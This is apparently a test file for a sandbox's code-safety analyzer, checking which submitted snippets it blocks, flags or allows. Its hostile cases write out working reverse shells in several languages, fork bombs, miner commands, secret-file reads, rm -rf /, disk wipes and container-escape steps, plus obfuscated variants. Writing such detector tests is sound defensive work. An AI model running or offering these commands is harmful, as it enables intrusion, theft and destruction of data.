import { describe, expect, it } from "vitest";
import { LANGUAGES, type LanguageId } from "@/lib/languages";
import { analyze } from "./analyze";

const scan = (language: LanguageId, code: string, stdin = "", args: string[] = []) =>
  analyze({ language, code, stdin, args });
const base64 = (text: string) => Buffer.from(text).toString("base64");
const hex = (text: string) => Buffer.from(text).toString("hex");

const HOSTILE: [name: string, language: LanguageId, code: string, rule: string][] = [
  ["classic fork bomb", "bash", ":(){ :|:& };:", "shell-fork-bomb"],
  ["named fork bomb", "bash", "bomb() { bomb | bomb & }; bomb", "shell-fork-bomb"],
  ["C fork loop", "c", "#include <unistd.h>\nint main(){ while(1) fork(); }", "fork-loop"],
  ["C for-loop fork", "c", "int main(){ for(;;){ fork(); } }", "fork-loop"],
  ["Python fork loop", "python", "import os\nwhile True:\n    os.fork()", "fork-loop"],
  ["PHP fork loop", "php", "<?php while(true) { pcntl_fork(); }", "fork-loop"],
  ["Ruby fork loop", "ruby", "loop { fork }", "fork-loop"],
  ["mining pool", "python", 'POOL = "stratum+tcp://pool.example:3333"', "mining-protocol"],
  ["miner binary", "bash", "./xmrig -o pool.example:443 -u wallet", "mining-software"],
  ["bash reverse shell", "bash", "bash -i >& /dev/tcp/10.0.0.1/4242 0>&1", "dev-tcp-shell"],
  ["netcat shell", "bash", "nc 10.0.0.1 4242 -e /bin/sh", "netcat-shell"],
  [
    "Python reverse shell",
    "python",
    'import socket,os,pty\ns=socket.socket()\ns.connect(("10.0.0.1",4242))\nos.dup2(s.fileno(),0)\npty.spawn("/bin/sh")',
    "socket-shell",
  ],
  [
    "Node reverse shell",
    "javascript",
    'const c=require("net").connect(4242,"10.0.0.1");const s=require("child_process").spawn("/bin/sh",[]);c.pipe(s.stdin)',
    "socket-shell",
  ],
  [
    "PHP reverse shell",
    "php",
    '<?php $s=fsockopen("10.0.0.1",4242);proc_open("/bin/sh -i",[$s,$s,$s],$p);',
    "socket-shell",
  ],
  ["metadata address", "python", 'get("http://169.254.169.254/latest/")', "cloud-metadata"],
  ["metadata as an integer", "bash", "curl http://2852039166/", "cloud-metadata"],
  ["shadow file", "python", 'open("/etc/shadow").read()', "secret-files"],
  ["SSH key", "bash", "cat ~/.ssh/id_rsa", "secret-files"],
  ["other environment", "bash", "cat /proc/1/environ", "process-environment"],
  ["all environments", "bash", "cat /proc/*/environ", "process-environment"],
  ["platform token", "javascript", "process.env.VERCEL_OIDC_TOKEN", "platform-tokens"],
  ["delete root", "bash", "rm -rf /", "delete-root"],
  ["delete root contents", "bash", "rm -r -f /*", "delete-root"],
  ["delete root from Python", "python", 'import shutil\nshutil.rmtree("/")', "delete-root"],
  ["delete root from Node", "javascript", 'fs.rmSync("/", { recursive: true })', "delete-root"],
  ["wipe disk", "bash", "dd if=/dev/zero of=/dev/vda", "overwrite-disk"],
  ["docker socket", "python", 'connect("/var/run/docker.sock")', "container-escape"],
  ["core pattern", "bash", "echo x > /proc/sys/kernel/core_pattern", "container-escape"],
  ["kernel module", "bash", "insmod ./evil.ko", "kernel-access"],
  ["account list", "python", 'open("/etc/passwd").read()', "system-files"],
  ["own process details", "bash", "cat /proc/self/status", "system-files"],
  ["process list", "python", 'open(f"/proc/{pid}/status")', "system-files"],
  ["kernel devices", "bash", "ls /sys/class/net", "system-files"],
  ["list root", "bash", "ls -la /", "other-folders"],
  ["list root and more", "bash", "echo hi && ls / | wc -l", "other-folders"],
  ["search everything", "bash", "find / -name '*.pem'", "other-folders"],
  ["leave the folder", "bash", "cd /home/ubuntu", "other-folders"],
  ["list root from Python", "python", 'import os\nos.listdir("/")', "other-folders"],
  ["list homes from Node", "javascript", 'fs.readdirSync("/home")', "other-folders"],
  ["run ls from C", "c", 'int main(){ system("ls /root"); }', "other-folders"],
  ["read homes from Java", "java", 'new File("/home").list()', "other-folders"],
  ["interfaces from bash", "bash", "ip addr show", "network-details"],
  ["interfaces from Node", "javascript", "os.networkInterfaces()", "network-details"],
  ["interfaces from Go", "go", "net.Interfaces()", "network-details"],
  ["own address", "python", "socket.gethostbyname(socket.gethostname())", "network-details"],
  ["curl", "bash", "curl -sL https://x.example/tool -o tool", "download"],
  ["download from a program", "python", 'os.system("wget http://x.example/a")', "download"],
  ["install packages", "bash", "sudo apt-get -y install nmap", "download"],
  ["install from Python", "python", 'os.system("pip install requests")', "download"],
  ["clone", "bash", "git clone https://github.com/a/b", "download"],
  ["sandbox driver", "python", 'open("/vercel/job/job.json")', "driver-tampering"],
];

const HIDDEN: [name: string, language: LanguageId, code: string, rule: string][] = [
  ["base64", "python", `exec(b64decode("${base64('open("/etc/shadow")')}"))`, "secret-files"],
  ["double base64", "python", `x = "${base64(base64("cat /etc/shadow"))}"`, "secret-files"],
  ["hex", "python", `bytes.fromhex("${hex("cat /etc/shadow")}")`, "secret-files"],
  ["hex escapes", "javascript", String.raw`f("\x2fetc\x2fshadow")`, "secret-files"],
  ["joined strings", "python", 'open("/etc" + "/sha" + "dow")', "secret-files"],
  ["PHP concatenation", "php", "<?php readfile('/etc'.'/shadow');", "secret-files"],
  ["reversed", "python", 'open("wodahs/cte/"[::-1])', "secret-files"],
  [
    "character codes",
    "javascript",
    `String.fromCharCode(${[..."cat /etc/shadow"].map((c) => c.charCodeAt(0)).join(", ")})`,
    "secret-files",
  ],
];

const BENIGN: [name: string, language: LanguageId, code: string][] = [
  ["a single fork", "c", 'int main(){ if (fork() == 0) puts("child"); wait(0); }'],
  ["an endless loop", "javascript", "while (true) { tick(); if (done) break; }"],
  ["a loop that mentions git", "python", 'while True:\n  print("fork me on GitHub")\n  break'],
  ["deleting a folder", "bash", "rm -rf /tmp/build ./dist"],
  ["deleting a relative path", "python", 'import shutil\nshutil.rmtree("/tmp/out")'],
  ["a socket server", "python", 'import socket\ns = socket.socket()\ns.bind(("", 80))'],
  ["running a command", "python", 'import subprocess\nsubprocess.run(["ls", "-la"])'],
  ["base64 of a greeting", "python", `print(b64decode("${base64("Hello there, world!")}"))`],
  ["mining in a game", "javascript", 'const minerals = ["iron"]; mine(minerals);'],
  ["a hash", "python", 'h = "5f4dcc3b5aa765d61d8327deb882cf99a1b2c3d4"'],
  ["a list of numbers", "python", "primes = [11, 13, 17, 19, 23, 29, 31, 37, 41, 43]"],
  ["own environment", "javascript", "console.log(process.env.HOME)"],
  ["a URL in a string", "go", 'url := "https://example.com/path" // a link'],
  ["Rust lifetimes", "rust", "fn f<'a>(x: &'a str) -> &'a str { x } // it's fine"],
  ["/dev/null", "bash", "ls > /dev/null 2>&1"],
  ["an interpreter line", "bash", "#!/usr/bin/env bash\nls -la\ncd ..\nls ./src /tmp"],
  ["routes", "javascript", 'app.get("/", home); app.get("/home", home); app.get("/sys", x);'],
  ["links", "typescript", '<><Link href="/">Home</Link><a href="/root">Root</a></>'],
  ["asking for an address", "python", 'ip = input("Enter an ip address: ")'],
  ["a path in its folder", "python", 'open("data/etc/passwd.txt")\nos.listdir(".")'],
  ["talking about tools", "python", 'print("go get some rest, then add npm")'],
  ["fetching data", "javascript", 'const r = await fetch("https://api.example.com/items");'],
  ["dividing", "javascript", "const half = find / 2; const x = ls / total;"],
  ["a grid walk", "python", 'for a in walk(tree): print(a, "/", b)'],
];

describe("analyze", () => {
  it.each(HOSTILE)("blocks: %s", (_name, language, code, rule) => {
    const result = scan(language, code);
    expect(result.findings.map((finding) => finding.rule)).toContain(rule);
    expect(result.verdict).toBe("block");
  });

  it.each(HIDDEN)("sees through: %s", (_name, language, code, rule) => {
    const result = scan(language, code);
    expect(result.findings).toContainEqual(expect.objectContaining({ rule, source: "hidden" }));
    expect(result.verdict).toBe("block");
  });

  it.each(BENIGN)("allows: %s", (_name, language, code) => {
    expect(scan(language, code)).toEqual({ verdict: "allow", score: 0, findings: [] });
  });

  it.each(LANGUAGES)("allows the $label starter", ({ id, starter }) => {
    expect(scan(id, starter).verdict).toBe("allow");
  });

  it("only flags a weak signal, and points to its line", () => {
    expect(scan("bash", "x=1\nsudo id")).toEqual({
      verdict: "flag",
      score: 40,
      findings: [
        {
          rule: "privilege-change",
          category: "sandbox-escape",
          title: "Tries to gain root",
          source: "code",
          line: 2,
        },
      ],
    });
  });

  it("flags a mini shell, a common exercise, without blocking it", () => {
    const shell =
      "int main(){ while(1){ fgets(line, 80, stdin); if (fork() == 0) execvp(argv[0], argv); wait(0); } }";
    expect(scan("c", shell).verdict).toBe("flag");
  });

  it("adds weak signals together", () => {
    const code = "echo aGk= | base64 -d | sh\nsudo id\nwhile(1){ x; fork(); }";
    expect(scan("bash", code).verdict).toBe("block");
  });

  it("flags but does not block matches in comments and input", () => {
    expect(scan("bash", "# never run rm -rf /\necho hi").verdict).toBe("flag");
    expect(scan("python", "print(input())", "cat /etc/shadow; rm -rf /").verdict).toBe("flag");
  });

  it("stays fast on the largest input, whatever it contains", () => {
    const nasty = [
      "a",
      "'",
      "/*",
      "nc -",
      "rm -r ",
      "while(1) ",
      "11, ",
      "ls -a ",
      "curl a",
      "pip -q ",
      '"+"',
      "\\x41",
      "curl |",
    ];
    for (const piece of nasty) {
      const started = performance.now();
      scan("javascript", piece.repeat(Math.floor(65536 / piece.length)));
      expect(performance.now() - started, JSON.stringify(piece)).toBeLessThan(500);
    }
  });
});
